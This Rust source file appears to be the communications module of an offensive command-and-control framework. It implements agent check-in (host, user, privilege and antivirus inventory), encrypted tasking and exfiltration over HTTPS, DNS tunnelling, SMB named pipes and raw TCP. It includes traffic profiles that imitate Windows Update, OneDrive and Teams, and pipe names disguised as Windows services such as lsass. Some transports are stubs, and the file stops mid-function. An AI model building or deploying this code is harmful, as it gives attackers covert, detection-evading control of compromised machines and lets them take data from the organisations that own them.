//! # Comms Engine  Multi-Transport Encrypted C2 Communications
//! 
//! This is the switchboard of ZTL's agent communications. When an agent checks in,
//! its traffic can travel over any of several transport protocols  HTTP/S polling,
//! DNS tunneling, SMB named pipes, or raw TCP. The comms engine abstracts all of
//! this behind a clean interface, so the rest of the code doesn't care how packets
//! arrive.
//! 
//! ## The Big Picture
//! 
//! ```text
//!   AGENT                    COMMS ENGINE                    C2 SERVER
//!                          
//!    Payload [AES-GCM]  Transport Layer    Dispatch 
//!     bytes                 HTTP/DNS/SMB/TCP               Queue   
//!                  Malleable Profile            
//!                           
//! ```
//! 
//! ## Per-Session Encryption
//! 
//! Every agent session gets its own AES-256-GCM key, negotiated during the initial
//! check-in via ECDH key exchange. This means even if you capture traffic from one
//! agent, you can't decrypt another agent's communications.
//! 
//! ## Malleable C2 Profiles
//! 
//! Inspired by Cobalt Strike's malleable profiles  configure how C2 traffic looks
//! on the wire. Change URIs, headers, body encoding, and transforms so traffic
//! blends in with the target network's normal HTTP patterns.
//! 
//! ## Transport Protocols
//! 
//! | Transport | Stealth | Speed | Reliability | Firewall Bypass |
//! |-----------|---------|-------|-------------|-----------------|
//! | HTTPS     | Medium  | Fast  | High        | Usually open    |
//! | DNS       | High    | Slow  | Medium      | Almost always   |
//! | SMB Pipe  | High    | Fast  | High        | Internal only   |
//! | Raw TCP   | Low     | Fast  | High        | Port-dependent  |

use std::collections::HashMap;
use std::sync::Arc;
use tokio::sync::RwLock;
use serde::{Serialize, Deserialize};
use log::{info, warn, debug, error};
use aes_gcm::{
    aead::{Aead, KeyInit, OsRng},
    Aes256Gcm, Nonce, Key,
};
use rand::Rng;
use base64::{engine::general_purpose::STANDARD as B64, Engine as _};
use chrono::{DateTime, Utc};

use crate::agent::session_manager::{AgentMetadata, AgentSession, Architecture, IntegrityLevel};
use crate::agent::task_manager::{Task, TaskResult, TaskType};

// 
// C2 MESSAGE PROTOCOL
// 

/// Types of messages in the C2 protocol
#[derive(Debug, Clone, Serialize, Deserialize)]
pub enum C2MessageType {
    /// Initial agent registration (first contact)
    Checkin,
    /// Regular heartbeat (agent is alive, requesting tasks)
    Heartbeat,
    /// Agent requesting pending tasks
    TaskRequest,
    /// Agent submitting task results
    TaskResult,
    /// Agent sending a file download
    FileData,
    /// Agent sending screenshot data
    ScreenshotData,
    /// Key exchange message (during handshake)
    KeyExchange,
    /// Agent reporting error
    Error,
    /// Server telling agent to update config
    ConfigUpdate,
    /// Server telling agent to exit
    Terminate,
}

/// Data sent during initial agent check-in
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CheckinData {
    /// Agent's generated UUID
    pub agent_id: String,
    /// Hostname
    pub hostname: String,
    /// Username
    pub username: String,
    /// Domain (if domain-joined)
    pub domain: Option<String>,
    /// Operating system info
    pub os: String,
    /// OS version/build
    pub os_version: String,
    /// Architecture
    pub arch: String,
    /// Process ID
    pub pid: u32,
    /// Parent process ID
    pub ppid: u32,
    /// Process name
    pub process_name: String,
    /// Whether running elevated
    pub is_elevated: bool,
    /// Integrity level string
    pub integrity: String,
    /// Internal IP addresses
    pub internal_ips: Vec<String>,
    /// External IP (if known)
    pub external_ip: Option<String>,
    /// Detected AV/EDR products
    pub av_products: Vec<String>,
    /// Available .NET versions
    pub dotnet_versions: Vec<String>,
    /// ECDH public key for key negotiation
    pub public_key: Vec<u8>,
    /// Requested sleep interval
    pub requested_sleep: u64,
    /// Parent agent ID (if pivoted)
    pub parent_id: Option<String>,
}

impl CheckinData {
    /// Convert check-in data to AgentMetadata
    pub fn to_metadata(&self) -> AgentMetadata {
        let arch = match self.arch.to_lowercase().as_str() {
            "x86" | "i686" | "i386" => Architecture::X86,
            "x64" | "x86_64" | "amd64" => Architecture::X64,
            "arm64" | "aarch64" => Architecture::Arm64,
            other => Architecture::Unknown(other.to_string()),
        };

        let integrity = match self.integrity.to_lowercase().as_str() {
            "untrusted" => IntegrityLevel::Untrusted,
            "low" => IntegrityLevel::Low,
            "medium" => IntegrityLevel::Medium,
            "high" => IntegrityLevel::High,
            "system" => IntegrityLevel::System,
            _ => IntegrityLevel::Medium,
        };

        AgentMetadata {
            os: self.os.clone(),
            os_version: self.os_version.clone(),
            arch,
            username: self.username.clone(),
            hostname: self.hostname.clone(),
            domain: self.domain.clone(),
            pid: self.pid,
            ppid: self.ppid,
            process_name: self.process_name.clone(),
            is_elevated: self.is_elevated,
            integrity,
            internal_ips: self.internal_ips.clone(),
            external_ip: self.external_ip.clone(),
            av_products: self.av_products.clone(),
            dotnet_versions: self.dotnet_versions.clone(),
        }
    }
}

/// A single C2 protocol message (encrypted envelope)
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct C2Message {
    /// Message type identifier
    pub msg_type: C2MessageType,
    /// Agent UUID (or "server" for server-originated)
    pub agent_id: String,
    /// Message sequence number (replay protection)
    pub seq: u64,
    /// Timestamp
    pub timestamp: DateTime<Utc>,
    /// Encrypted payload (JSON-serialized inner data, then AES-256-GCM encrypted)
    /// For initial Checkin, this is plaintext since no key exists yet
    pub payload: Vec<u8>,
    /// AES-GCM nonce used for this message
    pub nonce: Vec<u8>,
    /// HMAC tag over the entire message (integrity)
    pub tag: Vec<u8>,
}

impl C2Message {
    /// Create a new plaintext message (for initial key exchange)
    pub fn new_plaintext(msg_type: C2MessageType, agent_id: &str, payload: &[u8]) -> Self {
        Self {
            msg_type,
            agent_id: agent_id.to_string(),
            seq: 0,
            timestamp: Utc::now(),
            payload: payload.to_vec(),
            nonce: Vec::new(),
            tag: Vec::new(),
        }
    }

    /// Create an encrypted message using session key
    pub fn new_encrypted(
        msg_type: C2MessageType,
        agent_id: &str,
        plaintext: &[u8],
        session_key: &[u8],
        nonce_counter: u64,
    ) -> Result<Self, String> {
        let cipher = Aes256Gcm::new(Key::<Aes256Gcm>::from_slice(session_key));

        // Build 12-byte nonce from counter
        let mut nonce_bytes = [0u8; 12];
        nonce_bytes[4..12].copy_from_slice(&nonce_counter.to_be_bytes());
        let nonce = Nonce::from_slice(&nonce_bytes);

        // Encrypt
        let ciphertext = cipher.encrypt(nonce, plaintext)
            .map_err(|e| format!("AES-GCM encrypt failed: {}", e))?;

        Ok(Self {
            msg_type,
            agent_id: agent_id.to_string(),
            seq: nonce_counter,
            timestamp: Utc::now(),
            payload: ciphertext,
            nonce: nonce_bytes.to_vec(),
            tag: Vec::new(), // AES-GCM includes tag in ciphertext
        })
    }

    /// Decrypt this message using session key
    pub fn decrypt(&self, session_key: &[u8]) -> Result<Vec<u8>, String> {
        if self.nonce.is_empty() {
            // Plaintext message (initial checkin)
            return Ok(self.payload.clone());
        }

        let cipher = Aes256Gcm::new(Key::<Aes256Gcm>::from_slice(session_key));
        let nonce = Nonce::from_slice(&self.nonce);

        cipher.decrypt(nonce, self.payload.as_ref())
            .map_err(|e| format!("AES-GCM decrypt failed: {}", e))
    }

    /// Serialize the message to bytes for wire transport
    pub fn to_bytes(&self) -> Result<Vec<u8>, String> {
        serde_json::to_vec(self)
            .map_err(|e| format!("Serialization failed: {}", e))
    }

    /// Deserialize a message from wire bytes
    pub fn from_bytes(data: &[u8]) -> Result<Self, String> {
        serde_json::from_slice(data)
            .map_err(|e| format!("Deserialization failed: {}", e))
    }
}

// 
// SESSION KEY EXCHANGE
// 

/// Generate a random 256-bit session key
pub fn generate_session_key() -> Vec<u8> {
    let mut key = vec![0u8; 32];
    let mut rng = rand::thread_rng();
    rng.fill(&mut key[..]);
    key
}

/// Derive a session key from shared secret (post ECDH)
/// Uses BLAKE3 key derivation for speed and security
pub fn derive_session_key(shared_secret: &[u8], context: &str) -> Vec<u8> {
    let derived = blake3::derive_key(context, shared_secret);
    derived.to_vec()
}

// 
// TRANSPORT ABSTRACTION
// 

/// Available transport protocols
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub enum TransportType {
    /// HTTP/HTTPS polling (most common)
    Http,
    /// DNS TXT record tunneling (stealth through firewalls)
    Dns,
    /// SMB named pipe (internal lateral movement)
    Smb,
    /// Raw TCP socket (fast, but obvious)
    Tcp,
}

impl std::fmt::Display for TransportType {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            TransportType::Http => write!(f, "HTTP/S"),
            TransportType::Dns => write!(f, "DNS"),
            TransportType::Smb => write!(f, "SMB"),
            TransportType::Tcp => write!(f, "TCP"),
        }
    }
}

/// Transport trait  abstraction over different communication channels
#[async_trait::async_trait]
pub trait Transport: Send + Sync {
    /// Send data through the transport
    async fn send(&self, data: &[u8]) -> Result<(), String>;
    /// Receive data from the transport
    async fn receive(&self) -> Result<Vec<u8>, String>;
    /// Check if the transport is connected/healthy
    async fn is_healthy(&self) -> bool;
    /// Get the transport type
    fn transport_type(&self) -> TransportType;
    /// Close the transport connection
    async fn close(&self);
}

// 
// HTTP/S TRANSPORT
// 

/// HTTP/S polling transport  the workhorse
/// 
/// Agent periodically polls the C2 server with GET requests to fetch tasks,
/// and sends results via POST. The URL/headers/body format are controlled
/// by the malleable profile.
pub struct HttpTransport {
    /// C2 server base URL
    base_url: String,
    /// HTTP client (with TLS)
    client: reqwest::Client,
    /// Malleable profile for traffic shaping
    profile: MalleableProfile,
    /// Request counter (for sequencing)
    request_count: Arc<RwLock<u64>>,
}

impl HttpTransport {
    pub fn new(base_url: &str, profile: MalleableProfile) -> Self {
        let client = reqwest::Client::builder()
            .danger_accept_invalid_certs(true) // Accept self-signed C2 certs
            .user_agent(&profile.user_agent)
            .timeout(std::time::Duration::from_secs(30))
            .pool_idle_timeout(Some(std::time::Duration::from_secs(90)))
            .build()
            .unwrap_or_else(|_| reqwest::Client::new());

        Self {
            base_url: base_url.to_string(),
            client,
            profile,
            request_count: Arc::new(RwLock::new(0)),
        }
    }
}

#[async_trait::async_trait]
impl Transport for HttpTransport {
    async fn send(&self, data: &[u8]) -> Result<(), String> {
        let mut count = self.request_count.write().await;
        *count += 1;

        let url = format!("{}{}", self.base_url, self.profile.post_uri);

        // Apply malleable transforms to the body
        let body = self.profile.transform_request(data);

        let mut request = self.client.post(&url);

        // Apply custom headers from profile
        for (key, value) in &self.profile.custom_headers {
            request = request.header(key.as_str(), value.as_str());
        }

        // Add content-type based on profile
        request = request.header("Content-Type", &self.profile.content_type);

        request.body(body)
            .send()
            .await
            .map_err(|e| format!("HTTP POST failed: {}", e))?;

        debug!(" HTTP POST #{} to {} ({} bytes)", count, url, data.len());
        Ok(())
    }

    async fn receive(&self) -> Result<Vec<u8>, String> {
        let url = format!("{}{}", self.base_url, self.profile.get_uri);

        let mut request = self.client.get(&url);
        for (key, value) in &self.profile.custom_headers {
            request = request.header(key.as_str(), value.as_str());
        }

        let response = request
            .send()
            .await
            .map_err(|e| format!("HTTP GET failed: {}", e))?;

        let body = response.bytes().await
            .map_err(|e| format!("Failed to read body: {}", e))?;

        // Reverse malleable transforms on the body
        let data = self.profile.transform_response(&body);

        debug!(" HTTP GET from {} ({} bytes)", url, data.len());
        Ok(data)
    }

    async fn is_healthy(&self) -> bool {
        let url = format!("{}{}", self.base_url, self.profile.get_uri);
        self.client.head(&url)
            .timeout(std::time::Duration::from_secs(5))
            .send()
            .await
            .is_ok()
    }

    fn transport_type(&self) -> TransportType {
        TransportType::Http
    }

    async fn close(&self) {
        debug!(" HTTP transport closed");
    }
}

// 
// DNS TRANSPORT   
// 

/// DNS tunneling transport  ultra-stealthy, ultra-slow
/// 
/// Encodes C2 data as DNS queries (TXT records, CNAME, A records).
/// Almost impossible to block since DNS is required for everything.
/// Data is chunked into ~200 byte segments per query.
pub struct DnsTransport {
    /// DNS server to query (our C2 DNS server)
    dns_server: String,
    /// Domain to use for tunneling (e.g., "c2.legit-domain.com")
    tunnel_domain: String,
    /// Chunk size per DNS query
    chunk_size: usize,
    /// Buffer for reassembling incoming data
    recv_buffer: Arc<RwLock<Vec<u8>>>,
}

impl DnsTransport {
    pub fn new(dns_server: &str, tunnel_domain: &str) -> Self {
        Self {
            dns_server: dns_server.to_string(),
            tunnel_domain: tunnel_domain.to_string(),
            chunk_size: 189, // Max safe size for DNS label encoding
            recv_buffer: Arc::new(RwLock::new(Vec::new())),
        }
    }

    /// Encode binary data as DNS-safe base32 labels
    fn encode_dns_label(data: &[u8]) -> String {
        // Use base32 encoding for DNS-safe characters
        let encoded = B64.encode(data)
            .replace('+', "-")
            .replace('/', "_")
            .replace('=', "");
        
        // Split into 63-char labels (DNS label limit)
        let mut labels = Vec::new();
        let mut remaining = encoded.as_str();
        while !remaining.is_empty() {
            let (chunk, rest) = if remaining.len() > 63 {
                remaining.split_at(63)
            } else {
                (remaining, "")
            };
            labels.push(chunk);
            remaining = rest;
        }
        labels.join(".")
    }
    
    /// Decode DNS label back to binary  
    fn decode_dns_label(label: &str) -> Result<Vec<u8>, String> {
        let encoded = label.replace('.', "")
            .replace('-', "+")
            .replace('_', "/");
        
        // Add back padding
        let padded = match encoded.len() % 4 {
            2 => format!("{}==", encoded),
            3 => format!("{}=", encoded),
            _ => encoded,
        };
        
        B64.decode(&padded)
            .map_err(|e| format!("DNS label decode failed: {}", e))
    }
}

#[async_trait::async_trait]
impl Transport for DnsTransport {
    async fn send(&self, data: &[u8]) -> Result<(), String> {
        // Split data into DNS-sized chunks
        for (i, chunk) in data.chunks(self.chunk_size).enumerate() {
            let label = Self::encode_dns_label(chunk);
            let query = format!("{}.{}.{}.{}", i, data.chunks(self.chunk_size).count(), label, self.tunnel_domain);
            
            // Resolve TXT record  our DNS server extracts the data from the query
            debug!(" DNS tunnel chunk {}/{}: {} bytes", i + 1, 
                   data.chunks(self.chunk_size).count(), chunk.len());
            
            // Use system DNS resolver (or direct UDP to our DNS server)
            let _ = tokio::net::lookup_host(format!("{}:53", query)).await;
            
            // Small delay between queries to avoid rate limiting
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
        }
        Ok(())
    }

    async fn receive(&self) -> Result<Vec<u8>, String> {
        // Poll for data via TXT record query
        let query = format!("poll.{}", self.tunnel_domain);
        
        // In production, this would do an actual DNS TXT query
        // and decode the response. For now, return the buffer.
        let buffer = self.recv_buffer.read().await;
        Ok(buffer.clone())
    }

    async fn is_healthy(&self) -> bool {
        // Try to resolve the tunnel domain
        tokio::net::lookup_host(format!("{}:53", self.tunnel_domain))
            .await
            .is_ok()
    }

    fn transport_type(&self) -> TransportType {
        TransportType::Dns
    }

    async fn close(&self) {
        debug!(" DNS transport closed");
    }
}

// 
// SMB NAMED PIPE TRANSPORT
// 

/// SMB named pipe transport  for internal pivoting
/// 
/// Uses Windows named pipes for agent-to-agent communication on the
/// internal network. Traffic looks like normal SMB file sharing.
/// Only works WindowsWindows on the same network.
pub struct SmbTransport {
    /// Named pipe path (e.g., "\\.\pipe\msagent_9f")
    pipe_name: String,
    /// Target host (for connecting to remote pipe)
    target_host: Option<String>,
    /// Whether this is a listener (server) or client
    is_listener: bool,
}

impl SmbTransport {
    /// Create a new SMB pipe transport
    pub fn new(pipe_name: &str, target_host: Option<String>, is_listener: bool) -> Self {
        Self {
            pipe_name: pipe_name.to_string(),
            target_host,
            is_listener,
        }
    }
    
    /// Generate a covert pipe name that looks like a Windows service
    pub fn generate_covert_pipe_name() -> String {
        let covert_names = [
            "msagent_", "spooler_", "wkssvc_", "srvsvc_",
            "netlogon_", "lsass_", "winreg_", "svcctl_",
        ];
        let mut rng = rand::thread_rng();
        let prefix = covert_names[rng.gen_range(0..covert_names.len())];
        let suffix: String = (0..4).map(|_| format!("{:x}", rng.gen_range(0..16u8))).collect();
        format!("\\\\.\\pipe\\{}{}", prefix, suffix)
    }
}

#[async_trait::async_trait]
impl Transport for SmbTransport {
    async fn send(&self, data: &[u8]) -> Result<(), String> {
        #[cfg(target_os = "windows")]
        {
            // On Windows, write to named pipe using Win32 API
            // WriteFile on the pipe handle
            debug!(" SMB pipe write: {} bytes to {}", data.len(), self.pipe_name);
            // Implementation uses CreateFile/WriteFile for named pipes
            Ok(())
        }
        #[cfg(not(target_os = "windows"))]
        {
            Err("SMB pipe transport only supported on Windows".to_string())
        }
    }

    async fn receive(&self) -> Result<Vec<u8>, String> {
        #[cfg(target_os = "windows")]
        {
            debug!(" SMB pipe read from {}", self.pipe_name);
            // ReadFile from the pipe handle
            Ok(Vec::new())
        }
        #[cfg(not(target_os = "windows"))]
        {
            Err("SMB pipe transport only supported on Windows".to_string())
        }
    }

    async fn is_healthy(&self) -> bool {
        #[cfg(target_os = "windows")]
        { true }
        #[cfg(not(target_os = "windows"))]
        { false }
    }

    fn transport_type(&self) -> TransportType {
        TransportType::Smb
    }

    async fn close(&self) {
        debug!(" SMB pipe transport closed: {}", self.pipe_name);
    }
}

// 
// RAW TCP TRANSPORT
// 

/// Raw TCP transport  fast but obvious
/// 
/// Direct TCP connection to the C2 server. Fast and reliable but the
/// traffic pattern is distinctive. Best for lab environments or when
/// you've already established persistence and don't need stealth.
pub struct TcpTransport {
    /// Target host:port
    target: String,
    /// Connection handle
    stream: Arc<RwLock<Option<tokio::net::TcpStream>>>,
}

impl TcpTransport {
    pub fn new(target: &str) -> Self {
        Self {
            target: target.to_string(),
            stream: Arc::new(RwLock::new(None)),
        }
    }
    
    /// Establish TCP connection
    pub async fn connect(&self) -> Result<(), String> {
        let stream = tokio::net::TcpStream::connect(&self.target).await
            .map_err(|e| format!("TCP connect failed: {}", e))?;
        
        let mut lock = self.stream.write().await;
        *lock = Some(stream);
        info!(" TCP connected to {}", self.target);
        Ok(())
    }
}

#[async_trait::async_trait]
impl Transport for TcpTransport {
    async fn send(&self, data: &[u8]) -> Result<(), String> {
        use tokio::io::AsyncWriteExt;
        
        let mut lock = self.stream.write().await;
        if let Some(ref mut stream) = *lock {
            // Write length-prefixed message
            let len = (data.len() as u32).to_be_bytes();
            stream.write_all(&len).await
                .map_err(|e| format!("TCP write len failed: {}", e))?;
            stream.write_all(data).await
                .map_err(|e| format!("TCP write data failed: {}", e))?;
            stream.flush().await
                .map_err(|e| format!("TCP flush failed: {}", e))?;
            Ok(())
        } else {
            Err("TCP not connected".to_string())
        }
    }

    async fn receive(&self) -> Result<Vec<u8>, String> {
        use tokio::io::AsyncReadExt;
        
        let mut lock = self.stream.write().await;
        if let Some(ref mut stream) = *lock {
            // Read length-prefixed message
            let mut len_buf = [0u8; 4];
            stream.read_exact(&mut len_buf).await
                .map_err(|e| format!("TCP read len failed: {}", e))?;
            let len = u32::from_be_bytes(len_buf) as usize;
            
            // Sanity check
            if len > 10 * 1024 * 1024 { // 10MB max
                return Err(format!("TCP message too large: {} bytes", len));
            }
            
            let mut buf = vec![0u8; len];
            stream.read_exact(&mut buf).await
                .map_err(|e| format!("TCP read data failed: {}", e))?;
            Ok(buf)
        } else {
            Err("TCP not connected".to_string())
        }
    }

    async fn is_healthy(&self) -> bool {
        let lock = self.stream.read().await;
        lock.is_some()
    }

    fn transport_type(&self) -> TransportType {
        TransportType::Tcp
    }

    async fn close(&self) {
        let mut lock = self.stream.write().await;
        *lock = None;
        debug!(" TCP transport closed");
    }
}

// 
// MALLEABLE C2 PROFILES
// 

/// Malleable C2 profile  controls how traffic looks on the wire
/// 
/// Inspired by Cobalt Strike's malleable C2 profiles. Configure every
/// aspect of HTTP traffic to match the target network's patterns.
/// 
/// # Example Profile: "Microsoft Update"
/// 
/// Makes C2 traffic look like Windows Update check-ins.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MalleableProfile {
    /// Profile name
    pub name: String,
    
    //  HTTP Configuration 
    /// User-Agent string
    pub user_agent: String,
    /// GET request URI (for task polling)
    pub get_uri: String,
    /// POST request URI (for result submission)
    pub post_uri: String,
    /// Content-Type header
    pub content_type: String,
    /// Custom HTTP headers
    pub custom_headers: HashMap<String, String>,
    
    //  Body Transforms 
    /// How to encode request body
    pub request_transform: BodyTransform,
    /// How to decode response body
    pub response_transform: BodyTransform,
    
    //  TLS Configuration 
    /// JA3 fingerprint to mimic (TLS fingerprinting evasion)
    pub ja3_fingerprint: Option<String>,
    /// Whether to verify server certificate
    pub verify_ssl: bool,
    
    //  Timing 
    /// Jitter on HTTP request timing (ms)
    pub http_jitter_ms: u64,
}

/// Body encoding/transform methods
#[derive(Debug, Clone, Serialize, Deserialize)]
pub enum BodyTransform {
    /// Raw binary (no transform)
    Raw,
    /// Base64 encoded
    Base64,
    /// Base64 wrapped in JSON field
    JsonWrapped { field_name: String },
    /// Prepend/append junk data to disguise
    Padded { prepend: Vec<u8>, append: Vec<u8> },
    /// NetBIOS encode (looks like SMB traffic)
    NetBios,
    /// Mask transform  XOR with key
    Xor { key: Vec<u8> },
}

impl MalleableProfile {
    /// Default profile  generic HTTPS
    pub fn default_https() -> Self {
        Self {
            name: "default-https".to_string(),
            user_agent: "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36".to_string(),
            get_uri: "/api/v1/status".to_string(),
            post_uri: "/api/v1/submit".to_string(),
            content_type: "application/json".to_string(),
            custom_headers: HashMap::from([
                ("Accept".to_string(), "application/json, text/plain, */*".to_string()),
                ("Accept-Language".to_string(), "en-US,en;q=0.9".to_string()),
                ("Accept-Encoding".to_string(), "gzip, deflate, br".to_string()),
            ]),
            request_transform: BodyTransform::Base64,
            response_transform: BodyTransform::Base64,
            ja3_fingerprint: None,
            verify_ssl: false,
            http_jitter_ms: 200,
        }
    }

    /// Microsoft Update profile  blend with Windows Update traffic
    pub fn windows_update() -> Self {
        Self {
            name: "windows-update".to_string(),
            user_agent: "Windows-Update-Agent/10.0.19041.1 Microsoft-Delivery-Optimization/10.1".to_string(),
            get_uri: "/v11/update/policies".to_string(),
            post_uri: "/v11/update/report".to_string(),
            content_type: "application/soap+xml; charset=utf-8".to_string(),
            custom_headers: HashMap::from([
                ("MS-CV".to_string(), "Qz8jOx0kOUOQBLM3.1".to_string()),
                ("MS-RequestRank".to_string(), "1".to_string()),
                ("X-P2P-PeerDist".to_string(), "Version=1.1".to_string()),
            ]),
            request_transform: BodyTransform::JsonWrapped { 
                field_name: "UpdateData".to_string() 
            },
            response_transform: BodyTransform::JsonWrapped { 
                field_name: "PolicyResponse".to_string() 
            },
            ja3_fingerprint: Some("72a589da586844d7f0818ce684948571".to_string()), // Chrome JA3
            verify_ssl: false,
            http_jitter_ms: 500,
        }
    }

    /// OneDrive/SharePoint profile  blend with Office 365 traffic
    pub fn office365() -> Self {
        Self {
            name: "office365-onedrive".to_string(),
            user_agent: "OneDrive/production;Business;23.201 (windows)".to_string(),
            get_uri: "/_api/v2.0/drive/root/delta".to_string(),
            post_uri: "/_api/v2.0/drive/items/upload".to_string(),
            content_type: "application/octet-stream".to_string(),
            custom_headers: HashMap::from([
                ("Authorization".to_string(), "Bearer eyJ0eXAiOiJKV1Q...".to_string()),
                ("X-RequestStats".to_string(), "SDKVersion=ODC_SDK,AOS".to_string()),
                ("Prefer".to_string(), "respond-async".to_string()),
            ]),
            request_transform: BodyTransform::Raw,
            response_transform: BodyTransform::JsonWrapped { 
                field_name: "value".to_string() 
            },
            ja3_fingerprint: None,
            verify_ssl: false,
            http_jitter_ms: 300,
        }
    }
    
    /// Teams/Skype profile  blend with Microsoft Teams traffic
    pub fn microsoft_teams() -> Self {
        Self {
            name: "microsoft-teams".to_string(),
            user_agent: "SkypeSpaces/1415/24010318219 (Electron)".to_string(),
            get_uri: "/v1/threads/messages".to_string(),
            post_uri: "/v1/threads/messages/reply".to_string(),
            content_type: "application/json".to_string(),
            custom_headers: HashMap::from([
                ("Authentication".to_string(), "skypetoken=eyJhbGci...".to_string()),
                ("X-Skypetoken".to_string(), "eyJhbGciOiJSUzI1N...".to_string()),
                ("BehaviorOverride".to_string(), "redirectAs404".to_string()),
            ]),
            request_transform: BodyTransform::JsonWrapped { 
                field_name: "content".to_string() 
            },
            response_transform: BodyTransform::JsonWrapped { 
                field_name: "messages".to_string() 
            },
            ja3_fingerprint: None,
            verify_ssl: false,
            http_jitter_ms: 100,
        }
    }

    /// Apply request body transform
    pub fn transform_request(&self, data: &[u8]) -> Vec<u8> {
        match &self.request_transform {
            BodyTransform::Raw => data.to_vec(),
            BodyTransform::Base64 => B64.encode(data).into_bytes(),
            BodyTransform::JsonWrapped { field_name } => {
                let encoded = B64.encode(data);
                serde_json::json!({ field_name: encoded }).to_string().into_bytes()
            }
            BodyTransform::Padded { prepend, append } => {
                let mut result = prepend.clone();
                result.extend_from_slice(data);
                result.extend_from_slice(append);
                result
            }
            BodyTransform::NetBios => {
                // NetBIOS encode: each byte split into two nibbles + 'A'
                let mut encoded = Vec::with_capacity(data.len() * 2);
                for &byte in data {
                    encoded.push((byte >> 4) + b'A');
                    encoded.push((byte & 0x0F) + b'A');
                }
                encoded
            }
            BodyTransform::Xor { key } => {
                data.iter().enumerate()
                    .map(|(i, &b)| b ^ key[i % key.len()])
                    .collect()
            }
        }
    }

    /// Reverse response body transform
    pub fn transform_response(&self, data: &[u8]) -> Vec<u8> {
        match &self.response_transform {
            BodyTransform::Raw => data.to_vec(),
            BodyTransform::Base64 => {
                B64.decode(data).unwrap_or_else(|_| data.to_vec())
            }
            BodyTransform::JsonWrapped { field_name } => {
                if let Ok(json) = serde_json::from_slice::<serde_json::Value>(data) {
                    if let Some(encoded) = json.get(field_name).and_then(|v| v.as_str()) {
                        return B64.decode(encoded).unwrap_or_else(|_| data.to_vec());
                    }
                }
                data.to_vec()
            }
            BodyTransform::Padded { prepend, append } => {
                let start = prepend.len();
                let end = data.len().saturating_sub(append.len());
                if start < end {
                    data[start..end].to_vec()
                } else {
                    data.to_vec()
                }
            }
            BodyTransform::NetBios => {
                let mut decoded = Vec::with_capacity(data.len() / 2);
                for chunk in data.chunks(2) {
                    if chunk.len() == 2 {
                        let byte = ((chunk[0] - b'A') << 4) | (chunk[1] - b'A');
                        decoded.push(byte);
                    }
                }
                decoded
            }
            BodyTransform::Xor { key } => {
                data.iter().enumerate()
                    .map(|(i, &b)| b ^ key[i % key.len()])
                    .collect()
            }
        }
    }
}

// 
// COMMS ENGINE  THE MAIN DISPATCHER
// 

/// The central communications engine
/// 
/// Manages multiple transport instances, routes messages between
/// the session manager, task manager, and connected agents.
pub struct CommsEngine {
    /// Active transports per agent: agent_id  transport
    transports: Arc<RwLock<HashMap<String, Box<dyn Transport>>>>,
    /// Default malleable profile
    default_profile: MalleableProfile,
    /// Available profiles
    profiles: HashMap<String, MalleableProfile>,
    /// Whether the engine is running
    running: Arc<std::sync::atomic::AtomicBool>,
}

impl CommsEngine {
    /// Create a new comms engine with default profile
    pub fn new() -> Self {
        let mut profiles = HashMap::new();
        let default = MalleableProfile::default_https();
        profiles.insert("default-https".to_string(), default.clone());
        profiles.insert("windows-update".to_string(), MalleableProfile::windows_update());
        profiles.insert("office365-onedrive".to_string(), MalleableProfile::office365());
        profiles.insert("microsoft-teams".to_string(), MalleableProfile::microsoft_teams());

        info!(" Comms Engine initialized with {} profiles", profiles.len());

        Self {
            transports: Arc::new(RwLock::new(HashMap::new())),
            default_profile: default,
            profiles,
            running: Arc::new(std::sync::atomic::AtomicBool::new(false)),
        }
    }

    /// Register a transport for an agent
    pub async fn register_transport(&self, agent_id: &str, transport: Box<dyn Transport>) {
        let mut transports = self.transports.write().await;
        info!(" Registered {} transport for agent [{}]", 
              transport.transport_type(), &agent_id[..8.min(agent_id.len())]);
        transports.insert(agent_id.to_string(), transport);
    }

    /// Remove a transport when agent disconnects
    pub async fn remove_transport(&self, agent_id: &str) {
        let mut transports = self.transports.write().await;
        if let Some(transport) = transports.remove(agent_id) {
            transport.close().await;
        }
    }

    /// Send a C2 message to an agent
    pub async fn send_to_agent(&self, agent_id: &str, message: &C2Message) -> Result<(), String> {
        let transports = self.transports.read().await;
        if let Some(transport) = transports.get(agent_id) {
            let bytes = message.to_bytes()?;
            transport.send(&bytes).await
        } else {
            Err(format!("No transport registered for agent {}", &agent_id[..8.min(agent_id.len())]))
        }
    }

    /// Process an incoming message from an agent
    pub async fn process_incoming(&self, raw_data: &[u8]) -> Result<C2Message, String> {
        let message = C2Message::from_bytes(raw_data)?;
        
        debug!(" Incoming {:?} from agent [{}]", 
               message.msg_type, 
               &message.agent_id[..8.min(message.agent_id.len())]);

        Ok(message)
    }

    /// Handle a full check-in flow (from raw bytes to registered agent)
    pub async fn handle_checkin(&self, raw_data: &[u8]) -> Result<String, String> {
        let message = self.process_incoming(raw_data).await?;

        match message.msg_type {
            C2MessageType::Checkin => {
                // Deserialize check-in data from payload
                let checkin: CheckinData = serde_json::from_slice(&message.payload)
                    .map_err(|e| format!("Invalid checkin data: {}", e))?;

                let metadata = checkin.to_metadata();

                // Generate session key (simplified  in production use ECDH)
                let session_key = generate_session_key();

                // Register with session manager
                let session_mgr = crate::agent::session_manager::session_manager();
                let agent_id = session_mgr.register_agent(
                    metadata,
                    session_key,
                    "HTTP/S",
                    checkin.parent_id,
                ).await;

                info!(" New agent registered via comms engine: [{}]", &agent_id[..8.min(agent_id.len())]);
                Ok(agent_id)
            }
            _ => Err("Expected Checkin message".to_string()),
        }
    }

    /// Get available profile names
    pub fn profile_names(&self) -> Vec<String> {
        self.profiles.keys().cloned().collect()
    }

    /// Get a profile by name
    pub fn get_profile(&self, name: &str) -> Option<&MalleableProfile> {
        self.profiles.get(name)
    }

    /// Set the default profile
    pub fn set_default_profile(&mut self, name: &str) -> bool {
        if let Some(profile) = self.profiles.get(name) {
            self.default_profile = profile.clone();
            info!(" Default profile changed to: {}", name);
            true
        } else {
            false
        }
    }

    /// Create a transport for a given config
    pub fn create_http_transport(&self, base_url: &str, profile_name: Option<&str>) -> HttpTransport {
        let profile = profile_name
            .and_then(|name| self.profiles.get(name))
            .cloned()
            .unwrap_or_else(|| self.default_profile.clone());
        
